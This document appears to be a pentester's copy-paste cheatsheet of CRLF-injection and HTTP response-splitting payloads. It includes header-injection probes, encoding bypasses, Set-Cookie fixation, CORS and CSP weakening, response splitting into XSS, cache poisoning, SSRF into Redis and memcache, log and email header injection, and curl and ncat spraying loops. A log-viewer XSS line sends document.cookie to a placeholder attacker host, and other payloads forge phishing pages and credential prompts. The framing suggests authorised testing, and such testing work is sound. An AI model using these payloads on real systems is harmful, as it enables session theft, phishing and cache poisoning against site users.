# Payloads & Cheatsheet

Copy-paste library. Replace `‹…›` before use; swap noisy/destructive bits for
scoped PoCs (marker header, `print()`, own-host callback, own test accounts).
`<CR>`/`<LF>` mean the raw bytes when the context isn't URL-encoded.

---

## Detection (fire these first)

```
# marker-header probe (confirm header injection)
?x=1%0d%0aX-Canary-zqxj9:%20pwn
?x=1%0aX-Canary-zqxj9:%20pwn
?x=1%0dX-Canary-zqxj9:%20pwn
?x=1%250d%250aX-Canary-zqxj9:%20pwn
?x=1%E5%98%8A%E5%98%8DX-Canary-zqxj9:%20pwn
?x=1%u000d%u000aX-Canary-zqxj9:%20pwn

# response-split probe (status line should appear in body)
?x=1%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aFoo:bar

# path-segment sink
GET /redir/http://x%0d%0aX-Canary-zqxj9:1 HTTP/1.1

# verify raw with curl
curl -is "https://‹t›/redir?url=/a%0d%0aX-Canary-zqxj9:1" | sed -n '1,/^\r$/p'
```

---

## Line-break form ladder

```
%0d%0a            full CRLF
%0a               lone LF        (most productive bypass)
%0d               lone CR
%0d%0d%0a         mixed
%250d%250a        double URL-encode
%25%30%64%25%30%61  fully-encoded %0d%0a
%E5%98%8A%E5%98%8D  unicode LF+CR
%u000d%u000a      %u escape (IIS/.NET)
%0d%0a%09         CRLF + obs-fold tab
%0d%0a%20         CRLF + obs-fold space
```

---

## Injected single headers (combine with any break form)

```
# custom / PoC
%0d%0aX-Injected:%20pwned

# Set-Cookie (fixation / overwrite / parent-scope)
%0d%0aSet-Cookie:%20SESSION=‹known›;%20Path=/
%0d%0aSet-Cookie:%20csrf_token=;%20Max-Age=0
%0d%0aSet-Cookie:%20pref=x;%20Domain=.‹parent›;%20Path=/

# Location / redirect
%0d%0aLocation:%20https://‹your-host›
%0d%0aRefresh:%200;url=https://‹your-host›

# CORS (read authed data cross-origin)
%0d%0aAccess-Control-Allow-Origin:%20https://‹your-host›%0d%0aAccess-Control-Allow-Credentials:%20true

# Content-Type flip (render injected body)
%0d%0aContent-Type:%20text/html

# CSP (strip where effective / break page)
%0d%0aContent-Security-Policy:%20default-src%20*%20'unsafe-inline'%20'unsafe-eval'

# disable legacy XSS auditor
%0d%0aX-XSS-Protection:%200

# clickjacking enable
%0d%0aX-Frame-Options:%20ALLOWALL

# cache force
%0d%0aCache-Control:%20public,max-age=31536000

# credential-prompt phish
%0d%0aWWW-Authenticate:%20Basic%20realm="Session%20expired"
```

---

## Response splitting → XSS

```
# single-response body injection (server emits no body)
%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>print()</script>

# Content-Length truncate + body
%0d%0aContent-Length:0%0d%0a%0d%0a<svg onload=print()>

# chunked body past CL filters (23 hex = 35 bytes)
%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23%0d%0a<svg onload=alert(document.domain)>%0d%0a0%0d%0a

# full two-response split (cache/proxy)
%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type:text/html%0d%0aContent-Length:35%0d%0a%0d%0a<script>alert(document.domain)</script>

# phishing body replacement
%0d%0aContent-Length:0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type:text/html%0d%0aContent-Length:33%0d%0a%0d%0a<html>You have been phished</html>
```

---

## Unicode (ASCII-filter bypass) split

```
嘊嘍Content-Type:text/html嘊嘍嘊嘍嘼svg/onload=alert(document.domain)嘾
%E5%98%8A%E5%98%8DContent-Type:text/html%E5%98%8A%E5%98%8D%E5%98%8A%E5%98%8D%E5%98%BCsvg/onload=alert(document.domain)%E5%98%BE
# map: %E5%98%8A=LF  %E5%98%8D=CR  %E5%98%BC='<'  %E5%98%BE='>'
```

---

## Cache poisoning

```
# cache a forged XSS body
?x=1%0d%0aCache-Control:public,max-age=99999%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>print()</script>
# cache a forged redirect
?x=1%0d%0aLocation:https://‹your-host›%0d%0aCache-Control:public,max-age=99999
```

---

## Request-context / outbound (SSRF-adjacent)

```
# inject outbound header
http://internal/‹x›%0d%0aAuthorization:%20Bearer%20‹forged›
# smuggle an internal request
http://internal/%0d%0a%0d%0aGET%20/admin%20HTTP/1.1%0d%0aHost:internal%0d%0a%0d%0a
# urllib → Redis command injection (CVE-2019-9740 class)
http://‹redis-host›:6379/%0d%0aSET%20k%20v%0d%0aCONFIG%20SET%20dir%20/var/www%0d%0a
```

---

## Non-HTTP sinks

```
# log forging (raw CR/LF in a logged field)
User-Agent: x<CR><LF>[2026-01-01 00:00:00] INFO login ok user=victim
# stored XSS into a log viewer
Referer: "><svg onload=fetch('//‹your-host›/'+document.cookie)>
# email header injection (contact/subject field)
Name<CR><LF>Bcc: you@‹your-host›<CR><LF>Content-Type: text/html
# memcache second command
key%0d%0aset%20injected%200%200%204%0d%0apwnd%0d%0a
```

---

## curl / raw harness snippets

```bash
# raw header injection check across a param
for b in '%0d%0a' '%0a' '%0d' '%250d%250a' '%E5%98%8A%E5%98%8D'; do
  echo "== $b =="
  curl -is "https://‹t›/redir?url=/a${b}X-Canary-zqxj9:1" | grep -i 'x-canary'
done

# send RAW CRLF bytes in a header value (printf expands \r\n)
printf 'GET /?x=1 HTTP/1.1\r\nHost: ‹t›\r\nReferer: a\r\nX-Canary-zqxj9: 1\r\n\r\n' | ncat --ssl ‹t› 443

# qsreplace spray a marker-header payload over collected URLs
cat urls.txt | qsreplace '%0d%0aX-Canary-zqxj9:1' \
  | while read u; do curl -is "$u" | grep -qi 'x-canary' && echo "CRLF: $u"; done
```

> Grep-match ≠ exploit. Confirm the break is raw (not literal `%0d%0a`) and read
> the raw response. Keep destinations/callbacks on your own infrastructure.
